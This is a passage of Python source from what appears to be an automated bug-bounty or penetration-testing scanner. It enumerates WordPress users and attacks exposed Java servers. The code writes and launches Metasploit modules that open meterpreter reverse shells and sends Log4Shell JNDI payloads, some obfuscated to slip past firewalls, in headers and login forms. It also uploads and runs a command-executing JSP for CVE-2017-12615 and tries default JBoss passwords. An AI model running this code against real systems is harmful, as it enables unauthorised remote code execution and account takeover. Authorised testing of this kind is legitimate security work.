                        f'curl -sk -L --max-time 10 --max-redirs 2 {shlex.quote(host + "/wp-json/wp/v2/")} 2>/dev/null | head -c 4000',
                        max_redirects=2, max_body=4000),
                timeout=14
            )
            body_l = (body or "").lower()
            if ok_p and '"namespace"' in body_l and "wp/v2" in body_l:
                confirmed_wp_hosts.append(host)
                log("crit", f"WordPress confirmed live at {host} (wp/v2 namespace JSON)")
                confirmed = True
        if not confirmed:
            log("warn", f"WordPress fingerprint found for {host} but body proof missing — skipping WP recon (likely false positive, e.g. ASP.NET behind Cloudflare returning a generic 200 on /wp-login.php)")
    wp_hosts = confirmed_wp_hosts

    if wp_hosts:
        log("crit", f"WordPress confirmed on {len(wp_hosts)} host(s)")
        # audit-fix (finding 7): iterate ALL confirmed hosts (the confirmation
        # stage above already bounds this list) — the redundant ``[:5]`` here was
        # a second silent cap that would bite if the confirm cap is ever raised.
        for host in wp_hosts:
            safe = host.replace("://", "_").replace("/", "_").replace(":", "_")
            wp_out = os.path.join(exploit_dir, f"wordpress_{safe}.txt")
            results = [f"# WordPress recon — {host}\n"]

            # User enum via /?author=N
            for n in range(1, 4):
                ok, out = run_cmd(
                    cms_get(f"{host}/?author={n}",
                            f'curl -sk -D- -L {shlex.quote(host + "/?author=" + str(n))} 2>/dev/null | grep -iE "location:|author/" | head -3',
                            timeout=8, include_headers=True),
                    timeout=10
                )
                if ok and out.strip():
                    results.append(f"## author={n}\n{out}\n")

            # REST API user leak
            ok, out = run_cmd(
                f'curl -sk "{host}/wp-json/wp/v2/users" 2>/dev/null | python3 -m json.tool 2>/dev/null | head -40',
                timeout=10
            )
            if out.strip() and "name" in out:
                results.append(f"## /wp-json/wp/v2/users\n{out}\n")
                log("crit", f"WordPress user leak at {host}/wp-json/wp/v2/users")

            # xmlrpc check
            ok, out = run_cmd(
                f'curl -sk -X POST "{host}/xmlrpc.php" -d "<?xml version=\'1.0\'?><methodCall><methodName>system.listMethods</methodName></methodCall>" 2>/dev/null | head -5',
                timeout=10
            )
            if out.strip() and "methodResponse" in out:
                results.append(f"## xmlrpc.php\n{out[:300]}\n")
                log("crit", f"xmlrpc.php active at {host}")

            with open(wp_out, "w") as f:
                f.write("\n".join(results))
            log("ok", f"WordPress recon → {wp_out}")

            # Metasploit .rc for WordPress
            proto = "true" if host.startswith("https") else "false"
            port  = "443" if host.startswith("https") else "80"
            host_clean = host.replace("https://", "").replace("http://", "").rstrip("/")
            rc_path = os.path.join(msf_dir, f"wordpress_{safe}.rc")
            with open(rc_path, "w") as f:
                f.write(f"""use exploit/unix/webapp/wp_admin_shell_upload
set RHOSTS {host_clean}
set RPORT {port}
set SSL {proto}
set TARGETURI /
set USERNAME admin
set PASSWORD admin
set LHOST YOUR_IP
set LPORT 4445
set PAYLOAD php/meterpreter/reverse_tcp
show options
exploit
""")
            log("ok", f"WordPress Metasploit .rc → {rc_path}")
            run_msf(rc_path, label="WP admin shell upload", allow_destructive=allow_destructive)

    if not drupal_hosts and not wp_hosts:
        log("info", "No Drupal or WordPress hosts detected")

    _brain_phase_complete(
        "CMS EXPLOIT",
        True,
        detail=f"target={domain} drupal_hosts={len(drupal_hosts)} wp_hosts={len(wp_hosts)}",
        artifacts={"exploits": exploit_dir, "metasploit": msf_dir},
    )
    return True


# ── RCE Scan: Log4Shell + Tomcat CVE-2017-12615 + JBoss ─────────────────────────
def run_rce_scan(domain: str, allow_destructive: bool = False) -> bool:
    """
    Targeted RCE detection for Java/Tomcat/JBoss targets found during recon:

    1. Extract Java/Tomcat/JBoss/Spring targets from httpx_full.txt
    2. Log4Shell (CVE-2021-44228): inject JNDI payloads in User-Agent,
       X-Forwarded-For, Referer, X-Api-Version, POST body via interactsh OOB
    3. CVE-2017-12615 (Tomcat PUT JSP upload): attempt PUT /test.jsp,
       then GET to confirm code execution
    4. JBoss admin console exposure: probe /jmx-console/, /invoker/JMXInvokerServlet,
       /web-console/, /admin-console/ for unauthenticated access
    5. nuclei CVE templates for Tomcat + JBoss (cve-2017-12615, cve-2017-5638, etc.)
    6. Write all evidence to findings/{domain}/rce/
    """
    log("phase", f"RCE SCAN: {domain}")
    recon_dir   = _resolve_recon_dir(domain)
    rce_dir     = os.path.join(_resolve_findings_dir(domain, create=True), "rce")
    os.makedirs(rce_dir, exist_ok=True)
    if _brain and _brain.enabled:
        _brain.phase_start("RCE SCAN", f"target={domain}")

    live_file = os.path.join(recon_dir, "live", "httpx_full.txt")
    if not os.path.isfile(live_file):
        log("warn", "No httpx_full.txt — run recon first")
        _brain_phase_complete("RCE SCAN", False, detail=f"target={domain} missing httpx_full.txt")
        return False

    # ── Step 1: Extract Java / Tomcat / JBoss / Spring targets ──────────────────
    java_targets: list[str] = []
    tomcat_targets: list[str] = []
    jboss_targets: list[str] = []

    java_tech_re = r"(?i)tomcat|jboss|jee|java|spring|struts|wildfly|glassfish|weblogic|websphere|jsp"
    ok, out = run_cmd(
        f'grep -iE "{java_tech_re}" "{live_file}" | awk \'{{print $1}}\' | sort -u',
        timeout=10
    )
    for line in out.strip().splitlines():
        url = line.strip()
        if not url.startswith("http"):
            continue
        java_targets.append(url)
        if "tomcat" in url.lower():
            tomcat_targets.append(url)
        elif "jboss" in url.lower() or "wildfly" in url.lower():
            jboss_targets.append(url)

    # Also grep full lines to separate by technology from the tech column
    for line in open(live_file, errors="ignore"):
        url = line.split()[0].strip() if line.split() else ""
        if not url.startswith("http"):
            continue
        lline = line.lower()
        if ("tomcat" in lline) and url not in tomcat_targets:
            tomcat_targets.append(url)
            if url not in java_targets:
                java_targets.append(url)
        if ("jboss" in lline or "wildfly" in lline) and url not in jboss_targets:
            jboss_targets.append(url)
            if url not in java_targets:
                java_targets.append(url)

    # Deduplicate
    java_targets   = list(dict.fromkeys(java_targets))
    tomcat_targets = list(dict.fromkeys(tomcat_targets))
    jboss_targets  = list(dict.fromkeys(jboss_targets))

    log("info", f"Java targets: {len(java_targets)} | Tomcat: {len(tomcat_targets)} | JBoss: {len(jboss_targets)}")

    if not java_targets:
        log("info", "No Java/Tomcat/JBoss targets detected — skipping RCE scan")
        phase_manifest.record_phase(
            os.path.dirname(rce_dir), "RCE SCAN", status=phase_manifest.PHASE_SKIPPED,
            artifact_counts={"applicable_targets": 0},
        )
        # Preserve the legacy successful-evaluation return value so autonomy
        # does not retry a non-applicable check. The manifest records the skip.
        return True

    # ── Step 2: nuclei CVE templates (Tomcat + JBoss + Log4Shell) ───────────────
    nuclei_bin = _tool_bin("nuclei")
    from nuclei_scope import nuclei_scope_flags, record_nuclei_coverage
    nuclei_guard = "".join(" " + flag for flag in nuclei_scope_flags(recon_dir)) + _nuclei_rate_flags()
    nuclei_rce_out = os.path.join(rce_dir, "nuclei_rce.txt")
    if _which(nuclei_bin):
        targets_file = os.path.join(rce_dir, "java_targets.txt")
        # audit-fix (finding 8): write ALL java targets to the nuclei input file.
        # nuclei's own concurrency + run_cmd timeout bound runtime, so the old
        # ``[:30]`` only dropped hosts from the file while the log claimed the
        # capped count — under-scanning while over-reporting. Now the file and
        # the log both reflect the true total.
        with open(targets_file, "w") as f:
            f.write("\n".join(java_targets) + "\n")

        log("info", f"nuclei: CVE templates (tomcat, jboss, log4shell, rce) on {len(java_targets)} hosts")
        ok, out = run_cmd(
            f'{nuclei_bin} -l "{targets_file}" '
            f'-tags tomcat,jboss,log4shell,rce,cve '
            f'-severity critical,high,medium '
            f'-silent -o "{nuclei_rce_out}"{nuclei_guard} 2>/dev/null',
            timeout=int(os.environ.get("VIK_RCE_NUCLEI_TIMEOUT", "900")),
            watch_file=rce_dir,
            watch_phase="RCE SCAN"
        )
        record_nuclei_coverage(recon_dir, exit_code=0 if ok else 1)
        if os.path.exists(nuclei_rce_out):
            count = sum(1 for l in open(nuclei_rce_out) if l.strip())
            if count:
                log("crit", f"nuclei RCE: {count} findings → {nuclei_rce_out}")
                for l in open(nuclei_rce_out):
                    log("crit", f"  {l.strip()}")
            else:
                log("info", f"nuclei RCE: 0 findings")
        # Also run specifically on Tomcat/JBoss CVEs
        nuclei_tomcat_out = os.path.join(rce_dir, "nuclei_tomcat_cve.txt")
        nuclei_ok, _ = run_cmd(
            f'{nuclei_bin} -l "{targets_file}" '
            f'-id "CVE-2017-12615,CVE-2019-0232,CVE-2020-1938,CVE-2021-44228,CVE-2021-45046" '
            f'-silent -o "{nuclei_tomcat_out}"{nuclei_guard} 2>/dev/null',
            timeout=int(os.environ.get("VIK_RCE_CVE_TIMEOUT", "600")),
            watch_file=rce_dir,
            watch_phase="RCE SCAN"
        )
        record_nuclei_coverage(recon_dir, exit_code=0 if nuclei_ok else 1)
        if os.path.exists(nuclei_tomcat_out) and os.path.getsize(nuclei_tomcat_out) > 0:
            for l in open(nuclei_tomcat_out):
                log("crit", f"[CVE] {l.strip()}")
    else:
        log("warn", "nuclei not installed — skipping CVE template scan")

    # ── Step 3: Log4Shell (CVE-2021-44228) via interactsh OOB ───────────────────
    # Try to get interactsh URL from env or generate a placeholder
    oob_url = os.environ.get("INTERACTSH_URL", "").strip()
    interactsh_bin = _tool_bin("interactsh-client")

    log4shell_results: list[str] = []
    put_allowed_targets: list[str] = []
    put_upload_targets: list[str] = []
    rce_confirmed_targets: list[str] = []
    jboss_exposed_targets: list[str] = []
    jboss_default_cred_targets: list[str] = []

    # Start interactsh in background if binary available and no URL set
    interactsh_proc = None
    interactsh_log  = os.path.join(rce_dir, "interactsh_log.jsonl")
    if not oob_url and _which(interactsh_bin):
        log("info", "Starting interactsh-client for Log4Shell OOB callbacks...")
        try:
            # Merge stderr→stdout so we capture the OOB URL regardless of which stream
            # interactsh-client uses (it often prints it on stderr). Fork-safe launch
            # (posix_spawn): a subprocess.Popen here fork()s under live Network.framework
            # state and SIGSEGVs the child on macOS. _fork_safe_spawn returns a Popen-like
            # object with a text .stdout pipe + .poll()/.terminate().
            interactsh_proc = _fork_safe_spawn(
                [interactsh_bin, "-json", "-o", interactsh_log],
                shell=False, capture=True, merge_stderr=True,
            )
            # Read the RAW fd (os.read), NOT a buffered readline(): interactsh prints its banner
            # and the OOB URL in a single write, so select() (which polls the fd) + readline()
            # would return the banner and strand the URL inside the TextIOWrapper buffer — the fd
            # then reads empty, select says not-ready, and the URL is SILENTLY missed. Accumulate
            # raw bytes and regex-scan the buffer (handles a URL split across reads). Mirrors the
            # already-correct pattern at hunt.py ~1218.
            import select as _select
            import re as _re
            _fd = None
            if interactsh_proc.stdout:
                try:
                    _fd = interactsh_proc.stdout.fileno()
                except Exception:
                    _fd = None
            if _fd is not None:
                deadline = time.time() + 10
                _buf = b""
                while time.time() < deadline and not oob_url:
                    ready, _, _ = _select.select([_fd], [], [], 0.5)
                    if not ready:
                        continue
                    try:
                        chunk = os.read(_fd, 65536)
                    except OSError:
                        break
                    if not chunk:
                        break                              # EOF
                    _buf += chunk
                    m = _re.search(rb'([a-z0-9]+\.oast\.[a-z]+|[a-z0-9]+\.interact\.sh)', _buf)
                    if m:
                        oob_url = f"ldap://{m.group(1).decode('utf-8', 'replace')}"
                        log("ok", f"interactsh OOB: {oob_url}")
                        break
            if not oob_url:
                log("warn", "interactsh started but no OOB URL appeared within 10s")
        except Exception as e:
            log("warn", f"interactsh-client failed to start: {e}")
            interactsh_proc = None

    if not oob_url:
        # Fallback: use a static placeholder — will still test for connection attempts
        # that appear in server logs even without OOB
        log("warn", "No interactsh OOB URL — Log4Shell will use canary hostname (no live callback)")
        oob_url = f"ldap://log4shell-test.{domain}.scan.invalid"

    log4shell_payload = "${jndi:" + oob_url.replace("ldap://", "ldap://") + "/log4shell}"
    # Obfuscated variants to bypass simple WAF rules
    log4shell_variants = [
        "${jndi:" + oob_url.replace("ldap://", "ldap://") + "/a}",
        "${${lower:j}ndi:ldap://" + oob_url.split("//")[-1] + "/b}",
        "${${::-j}${::-n}${::-d}${::-i}:ldap://" + oob_url.split("//")[-1] + "/c}",
        "${jndi:${lower:l}${lower:d}a${lower:p}://" + oob_url.split("//")[-1] + "/d}",
    ]

    log4shell_out = os.path.join(rce_dir, "log4shell.txt")
    log4s_results = [f"# Log4Shell (CVE-2021-44228) — {domain}\n# OOB: {oob_url}\n"]

    # audit-fix (finding 8): Log4Shell runs on the Java-confirmed host set, a
    # bounded list; iterate ALL of it (each curl is ``-m 5`` bounded) instead of
    # silently dropping hosts past the first 20 on this confirmed-tech path.
    if len(java_targets) > 20:
        log("info", f"Log4Shell: probing all {len(java_targets)} Java-confirmed host(s)")
    for target_url in java_targets:
        for payload in log4shell_variants[:2]:  # 2 variants per host to limit noise
            # Inject in User-Agent, X-Forwarded-For, Referer
            headers = [
                ("User-Agent", payload),
                ("X-Forwarded-For", payload),
                ("X-Api-Version", payload),
            ]
            for header_name, header_value in headers:
                _, out = run_cmd_args(
                    [
                        "curl", "-sk", "-m", "5",
                        "-H", f"{header_name}: {header_value}",
                        target_url,
                        "-o", "/dev/null",
                        "-w", "%{http_code}",
                    ],
                    timeout=10,
                )
                status = out.strip().splitlines()[-1] if out.strip() else ""
                if status and status not in ("000", ""):
                    log4s_results.append(f"[{status}] {target_url} | header={header_name}")

        # Also inject in POST body params common to login forms
        for path in ("/login", "/api/login", "/j_security_check", "/auth"):
            _, out = run_cmd_args(
                [
                    "curl", "-sk", "-m", "5", "-X", "POST",
                    f"{target_url}{path}",
                    "-d", f"username={log4shell_variants[0]}&password=test",
                    "-H", "Content-Type: application/x-www-form-urlencoded",
                    "-o", "/dev/null",
                    "-w", "%{http_code}",
                ],
                timeout=10,
            )
            status = out.strip().splitlines()[-1] if out.strip() else ""
            if status and status not in ("000", ""):
                log4s_results.append(f"[{status}] {target_url}{path} | POST body log4shell")

    with open(log4shell_out, "w") as f:
        f.write("\n".join(log4s_results))
    log("ok", f"Log4Shell probes sent → {log4shell_out}")

    # Wait for OOB callbacks (8 seconds)
    if interactsh_proc:
        log("info", "Waiting 8s for Log4Shell OOB callbacks...")
        time.sleep(8)
        # Check the jsonl log for any callbacks
        if os.path.exists(interactsh_log):
            with open(interactsh_log) as f:
                callbacks = [l for l in f if l.strip()]
            if callbacks:
                log("crit", f"Log4Shell OOB CALLBACKS RECEIVED: {len(callbacks)}")
                for cb in callbacks:
                    log("crit", f"  {cb.strip()}")
                with open(log4shell_out, "a") as f:
                    f.write("\n\n# OOB CALLBACKS\n" + "\n".join(callbacks))
            else:
                log("info", "No OOB callbacks (may need longer wait or firewall blocks DNS)")
        interactsh_proc.terminate()

    # ── Step 4: CVE-2017-12615 (Tomcat PUT JSP upload RCE) ──────────────────────
    tomcat_rce_out = os.path.join(rce_dir, "tomcat_put_rce.txt")
    tomcat_results = [f"# CVE-2017-12615 Tomcat PUT RCE — {domain}\n"]

    # Detect Tomcat targets: any Java target running Tomcat based on Server header or tech tag.
    # audit-fix (finding 8): when Tomcat is CONFIRMED (tomcat_targets), test the
    # whole confirmed set; only the unconfirmed java fallback keeps a heuristic
    # ``[:10]`` bound. The downstream loop iterates put_targets in full.
    put_targets = tomcat_targets if tomcat_targets else java_targets[:10]
    if put_targets and not allow_destructive:
        log(
            "warn",
            "Tomcat PUT/JSP execution probe skipped - pass --allow-destructive only with "
            "explicit authorization for remote file creation and execution.",
        )
        _mark_degraded(
            "rce_scan",
            "Tomcat PUT/JSP execution probe skipped without explicit destructive authorization",
        )
        put_targets = []
    if len(put_targets) > 10:
        log("info", f"Tomcat PUT RCE: probing {len(put_targets)} confirmed Tomcat host(s)")

    jsp_content = """<%@ page import="java.io.*" %>
<%
out.println("CVE-2017-12615-CONFIRMED");
try {
    Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh","-c","id"});
    BufferedReader reader = new BufferedReader(new InputStreamReader(p.getInputStream()));
    String line;
    while ((line = reader.readLine()) != null) {
        out.println(line);
    }
}
catch (Exception e) {
    out.println("EXEC_ERROR:" + e.getClass().getName() + ":" + e.getMessage());
}
%>
"""
    test_jsp = f"test{int(time.time()) % 10000}.jsp"
    jsp_payload_path = os.path.join(rce_dir, f"{test_jsp}.payload")
    with open(jsp_payload_path, "w") as jsp_file:
        jsp_file.write(jsp_content)

    for target_url in put_targets:
        # Test 1: OPTIONS to see allowed methods
        _, out = run_cmd_args(
            ["curl", "-sk", "-m", "5", "-X", "OPTIONS", "-D-", "-o", "/dev/null", f"{target_url}/"],
            timeout=10,
        )
        allow_headers = [line.strip() for line in out.splitlines() if line.lower().startswith("allow:")]
        if allow_headers:
            allow_text = "\n".join(allow_headers)
            tomcat_results.append(f"## OPTIONS {target_url}/\n{allow_text}\n")
            if any("put" in header.lower() for header in allow_headers):
                put_allowed_targets.append(target_url)
                log("crit", f"PUT method ALLOWED on {target_url}/ — CVE-2017-12615 candidate!")

        should_attempt_put = target_url in tomcat_targets or target_url in put_allowed_targets
        if not should_attempt_put:
            tomcat_results.append(f"## PUT {target_url}/{test_jsp}\nSKIPPED (no Tomcat marker and no PUT method advertised)\n")
            continue

        # Test 2: Attempt PUT upload (Tomcat 5.x/7.x with DefaultServlet readonly=false)
        _, put_out = run_cmd_args(
            [
                "curl", "-sk", "-m", "5", "-X", "PUT",
                f"{target_url}/{test_jsp}",
                "-H", "Content-Type: application/octet-stream",
                "--data-binary", f"@{jsp_payload_path}",
                "-w", "\n%{http_code}",
            ],
            timeout=15,
        )
        tomcat_results.append(f"## PUT {target_url}/{test_jsp}\n{put_out.strip()}\n")
        status = put_out.strip().splitlines()[-1] if put_out.strip() else ""

        if status in ("201", "204"):
            put_upload_targets.append(target_url)
            log("crit", f"CVE-2017-12615: PUT 201/204 on {target_url}/{test_jsp} — UPLOAD ACCEPTED!")
            # Test 3: Execute the uploaded JSP
            _, exec_out = run_cmd_args(
                ["curl", "-sk", "-m", "5", f"{target_url}/{test_jsp}"],
                timeout=10,
            )
            tomcat_results.append(f"## GET (exec) {target_url}/{test_jsp}\n{exec_out[:500]}\n")
            if "CVE-2017-12615-CONFIRMED" in exec_out or "uid=" in exec_out:
                rce_confirmed_targets.append(target_url)
                log("crit", f"RCE CONFIRMED on {target_url} via CVE-2017-12615!")
                safe_t = target_url.replace("://", "_").replace("/", "_").replace(":", "_")
                with open(os.path.join(rce_dir, f"RCE_CONFIRMED_CVE-2017-12615_{safe_t}.txt"), "w") as f:
                    f.write(f"TARGET: {target_url}\nCVE: CVE-2017-12615\nEVIDENCE:\n{exec_out}\n")
                # Auto-run Metasploit for Tomcat AJP / PUT RCE
                proto_t = "true" if target_url.startswith("https") else "false"
                port_t  = "443" if target_url.startswith("https") else "80"
                host_t  = target_url.replace("https://","").replace("http://","").rstrip("/")
                rc_tomcat = os.path.join(rce_dir, f"msf_tomcat_{safe_t}.rc")
                with open(rc_tomcat, "w") as f:
                    f.write(f"""use exploit/multi/http/tomcat_jsp_upload_bypass
set RHOSTS {host_t}
set RPORT {port_t}
set SSL {proto_t}
set LHOST YOUR_IP
set LPORT 4447
set PAYLOAD java/meterpreter/reverse_tcp
exploit
""")
                run_msf(rc_tomcat, label="CVE-2017-12615 Tomcat PUT", allow_destructive=allow_destructive)
            # Clean up uploaded file
            run_cmd_args(["curl", "-sk", "-m", "5", "-X", "DELETE", f"{target_url}/{test_jsp}"], timeout=5)
        elif status == "403":
            tomcat_results.append(f"  → 403 (readonly=true or auth required — Tomcat DefaultServlet protected)\n")
        elif status == "405":
            tomcat_results.append(f"  → 405 Method Not Allowed\n")
        elif status:
            tomcat_results.append(f"  → HTTP {status}\n")

    with open(tomcat_rce_out, "w") as f:
        f.write("\n".join(tomcat_results))
    log("ok", f"Tomcat PUT RCE results → {tomcat_rce_out}")

    # ── Step 5: JBoss admin console exposure ─────────────────────────────────────
    jboss_probe_out = os.path.join(rce_dir, "jboss_admin.txt")
    jboss_results   = [f"# JBoss Admin Console Exposure — {domain}\n"]

    # Probe all Java targets (not just detected JBoss — many show JBoss default page
    # without flagging the tech header).
    # audit-fix (finding 8): when JBoss is CONFIRMED (jboss_targets), probe the
    # full confirmed set; only the unconfirmed java fallback keeps the heuristic
    # ``[:10]`` bound. The old extra ``[:20]`` cap (here and in the loop) silently
    # dropped confirmed JBoss hosts — mark a degradation if it would have bitten.
    if jboss_targets:
        jboss_probe_targets = list(dict.fromkeys(jboss_targets))
    else:
        jboss_probe_targets = list(dict.fromkeys(java_targets[:10]))

    jboss_paths = [
        "/jmx-console/",
        "/jmx-console/HtmlAdaptor",
        "/web-console/",
        "/web-console/ServerInfo.jsp",
        "/admin-console/",
        "/invoker/JMXInvokerServlet",
        "/invoker/EJBInvokerServlet",
        "/management/",
        "/console/",
        "/ha-console/",
    ]

    jboss_block_terms = (
        "unauthorized activity has been detected",
        "unauthorized request blocked",
        "access denied",
        "request blocked",
        "forbidden",
        "web application firewall",
    )

    for target_url in jboss_probe_targets:
        for path in jboss_paths:
            _, out = run_cmd_args(
                ["curl", "-sk", "-m", "5", "-w", "\n%{http_code}", f"{target_url.rstrip('/')}{path}"],
                timeout=10,
            )
            lines = out.strip().splitlines()
            status = lines[-1] if lines else "000"
            body   = "\n".join(lines[:-1])[:200] if len(lines) > 1 else ""

            if status in ("200", "302", "301"):
                jboss_results.append(f"[{status}] {target_url}{path}")
                # Check for unauthenticated JMX console
                if status == "200" and any(kw in body.lower() for kw in ("jmx", "mbean", "server info", "jboss", "wildfly", "operation")):
                    jboss_exposed_targets.append(f"{target_url}{path}")
                    log("crit", f"JBoss admin EXPOSED (unauth): {target_url}{path}")
                    jboss_results.append(f"  → EXPOSED: {body[:150]}")
                    # Write confirmed finding + auto-run MSF
                    safe = target_url.replace("://", "_").replace("/", "_").replace(":", "_")
                    with open(os.path.join(rce_dir, f"JBOSS_EXPOSED_{safe}.txt"), "w") as f:
                        f.write(f"TARGET: {target_url}{path}\nSTATUS: {status}\nEVIDENCE:\n{body}\n")
                    proto_j = "true" if target_url.startswith("https") else "false"
                    port_j  = "443" if target_url.startswith("https") else "80"
                    host_j  = target_url.replace("https://","").replace("http://","").rstrip("/")
                    rc_jboss = os.path.join(rce_dir, f"msf_jboss_{safe}.rc")
                    with open(rc_jboss, "w") as fh:
                        fh.write(f"""use exploit/multi/http/jboss_maindeployer
set RHOSTS {host_j}
set RPORT {port_j}
set SSL {proto_j}
set LHOST YOUR_IP
set LPORT 4448
set PAYLOAD java/meterpreter/reverse_tcp
exploit
""")
                    run_msf(rc_jboss, label="JBoss MainDeployer", allow_destructive=allow_destructive)
                elif status == "200" and any(term in body.lower() for term in jboss_block_terms):
                    jboss_results.append(f"  → BLOCKED/WAF: {body[:80]}")
                elif status == "200":
                    jboss_results.append(f"  → 200 without JBoss markers: {body[:80]}")
            elif status == "401":
                jboss_results.append(f"[401] {target_url}{path} — auth required (try default creds)")
                # Test default credentials: admin:admin, admin:password, admin:jboss
                for cred in ("admin:admin", "admin:password", "admin:jboss", "jboss:jboss"):
                    _, out = run_cmd_args(
                        [
                            "curl", "-sk", "-m", "5",
                            "-u", cred,
                            "-w", "\n%{http_code}",
                            f"{target_url.rstrip('/')}{path}",
                        ],
                        timeout=8,
                    )
                    lines = out.strip().splitlines()
                    cred_status = lines[-1] if lines else "000"
                    if cred_status == "200":
                        jboss_default_cred_targets.append(f"{target_url}{path}")
                        log("crit", f"JBoss DEFAULT CREDS WORK: {target_url}{path} — {cred}")
                        jboss_results.append(f"  → DEFAULT CREDS: {cred} at {target_url}{path}")
                        safe = target_url.replace("://", "_").replace("/", "_").replace(":", "_")
                        with open(os.path.join(rce_dir, f"JBOSS_DEFAULTCREDS_{safe}.txt"), "w") as f:
                            f.write(f"TARGET: {target_url}{path}\nCREDS: {cred}\nSTATUS: 200\n")
                        break

    with open(jboss_probe_out, "w") as f:
        f.write("\n".join(jboss_results))
    log("ok", f"JBoss admin probe results → {jboss_probe_out}")

    # ── Step 6: Summary ──────────────────────────────────────────────────────────
    summary_lines = [
        f"Target domain: {domain}",
        f"Java targets: {len(java_targets)}",
        f"Tomcat targets: {len(tomcat_targets)}",
        f"JBoss targets: {len(jboss_targets)}",
        f"Confirmed RCE: {len(rce_confirmed_targets)}",
        f"JBoss exposed consoles: {len(jboss_exposed_targets)}",
        f"JBoss default-creds hits: {len(jboss_default_cred_targets)}",
        f"Tomcat PUT-allowed hosts: {len(put_allowed_targets)}",
        f"Tomcat PUT upload-accepted hosts: {len(put_upload_targets)}",
        f"Log4Shell OOB callbacks: {_line_count(interactsh_log) if os.path.isfile(interactsh_log) else 0}",
        f"Nuclei RCE hits: {_line_count(nuclei_rce_out) if os.path.isfile(nuclei_rce_out) else 0}",
        f"Nuclei Tomcat/JBoss CVE hits: {_line_count(nuclei_tomcat_out) if os.path.isfile(nuclei_tomcat_out) else 0}",
    ]
    if put_allowed_targets:
        summary_lines.append("Tomcat PUT candidates: " + ", ".join(put_allowed_targets[:5]))
    if put_upload_targets:
        summary_lines.append("Tomcat upload-accepted hosts: " + ", ".join(put_upload_targets[:5]))
    if rce_confirmed_targets:
        summary_lines.append("Confirmed RCE targets: " + ", ".join(rce_confirmed_targets[:5]))
    if jboss_exposed_targets:
        summary_lines.append("JBoss exposed targets: " + ", ".join(jboss_exposed_targets[:5]))
    if jboss_default_cred_targets:
        summary_lines.append("JBoss default-cred targets: " + ", ".join(jboss_default_cred_targets[:5]))
    with open(os.path.join(rce_dir, "summary.txt"), "w") as handle:
        handle.write("\n".join(summary_lines) + "\n")

    if rce_confirmed_targets:
        log("crit", f"RCE CONFIRMED: {len(rce_confirmed_targets)} target(s) → {rce_dir}/")
        for target in rce_confirmed_targets:
            log("crit", f"  {target}")
    else:
        log("info", f"RCE scan complete — no confirmed RCE (review {rce_dir}/ manually)")
        if put_allowed_targets:
            log("warn", f"Tomcat PUT candidates: {', '.join(put_allowed_targets[:5])}")
        if jboss_exposed_targets:
            log("warn", f"JBoss consoles exposed (not confirmed RCE): {', '.join(jboss_exposed_targets[:5])}")
        if jboss_default_cred_targets:
            log("warn", f"JBoss default-cred exposures (not confirmed RCE): {', '.join(jboss_default_cred_targets[:5])}")

    _brain_phase_complete(
        "RCE SCAN",
        True,
        detail=(
            f"target={domain} java_targets={len(java_targets)} tomcat_targets={len(tomcat_targets)} "
            f"jboss_targets={len(jboss_targets)} confirmed_rce={len(rce_confirmed_targets)} "
            f"put_candidates={len(put_allowed_targets)} jboss_exposed={len(jboss_exposed_targets)} "
            f"jboss_default_creds={len(jboss_default_cred_targets)} "
            f"top_hosts={','.join((rce_confirmed_targets or put_allowed_targets or jboss_exposed_targets or jboss_default_cred_targets)[:3]) or 'none'}"
        ),
        artifacts={"rce": rce_dir},
    )
    return True


# ── v7.2.0: email authentication & mail security audit ─────────────────────────
def _journal_email_audit_findings(domain: str, findings: list) -> None:
    """Append every email-auth finding to hunt-memory/journal.jsonl.

    v7.4.0 — wires email_audit into the same journal pipeline that
    /pickup <target> reads from, so next session's warm-restart surfaces
    SPF/DMARC/DKIM findings alongside everything else the scanner caught.

    Silently no-ops if the journal import or write fails — the email
    audit itself already succeeded; a journal miss shouldn't abort it.
    """
    if not findings:
        return
    try:
        from memory.hunt_journal import HuntJournal
        from memory.schemas import make_journal_entry
    except Exception:
        return  # Memory package not available — skip cleanly.

    # Hunt memory lives under the project-level hunt-memory/ dir.
    journal_path = os.path.join(BASE_DIR, "hunt-memory", "journal.jsonl")
    journal = HuntJournal(journal_path)
    for f in findings:
        try:
            entry = make_journal_entry(
                target=f.get("target", domain),
                action=f.get("action", "scan"),
                vuln_class=f.get("vuln_class", "email_unknown"),
                endpoint=f.get("endpoint", f"dns:email:{domain}"),
                result=f.get("result", "confirmed"),
                severity=f.get("severity"),
                notes=f.get("notes"),
                tags=f.get("tags"),
            )
            journal.append(entry)
        except Exception:
            continue


def run_email_audit(domain: str, *, smtp_probe: bool = False) -> bool:
    """Run email_audit.py against ``domain`` — SPF/DMARC/DKIM/MTA-STS/BIMI/DNSSEC.

    New recon class ported from venkatas/subspace-sentinel in v7.2.0. Writes
    the raw JSON report to ``recon/<target>/email_auth/audit.json`` and a
    distilled finding list (severity + title) to ``findings/<target>/
    email_auth/findings.json`` so the downstream HTML reporter picks it up
    alongside the other scanner outputs.

    Silently skips when ``email_audit.py`` is missing, when the binary has
    no ``dnspython`` (one import away but optional), or when the target isn't
    a real FQDN (IP / CIDR hunts bypass this phase).
    """
    log("phase", f"EMAIL-AUDIT: {domain}")
    if _brain and _brain.enabled:
        _brain.phase_start("EMAIL-AUDIT", f"target={domain}")

    script = os.path.join(SCRIPT_DIR, "email_audit.py")
    if not os.path.isfile(script):
        log("warn", "email_audit.py not found — skipping email auth audit")
        _brain_phase_complete("EMAIL-AUDIT", False,
                               detail=f"target={domain} script missing")
        return False

    # Skip for IP / CIDR — SPF / DMARC are DNS-scoped to the hostname.
    if re.match(r"^\d+\.\d+\.\d+\.\d+(/\d+)?$", domain):
        log("info", f"email audit skipped — IP/CIDR target ({domain})")
        _brain_phase_complete("EMAIL-AUDIT", True,
                               detail=f"target={domain} ip-target-skip")
        return True

    recon_dir = _resolve_recon_dir(domain)
    findings_dir = _resolve_findings_dir(domain, create=True)
    audit_dir = os.path.join(recon_dir, "email_auth")
    os.makedirs(audit_dir, exist_ok=True)
    audit_json = os.path.join(audit_dir, "audit.json")

    smtp_flag = " --smtp-probe" if smtp_probe else ""
    ok, out = run_cmd(
        f'python3 "{script}" "{domain}" --json --skip-http --timeout 6'
        f' --output "{audit_json}"{smtp_flag}',
        timeout=180,
    )
    if not ok or not os.path.isfile(audit_json):
        log("warn", f"email audit failed for {domain}")
        _brain_phase_complete("EMAIL-AUDIT", False,
                               detail=f"target={domain} audit-errored")
        return False

    # v7.3.0 — convert via the adapter so findings carry the standard
    # memory/schemas.py shape and flow directly into the HTML reporter
    # + hunt-memory journal without custom handling.
    try:
        from email_audit_adapter import load_and_convert, severity_histogram
    except Exception as e:
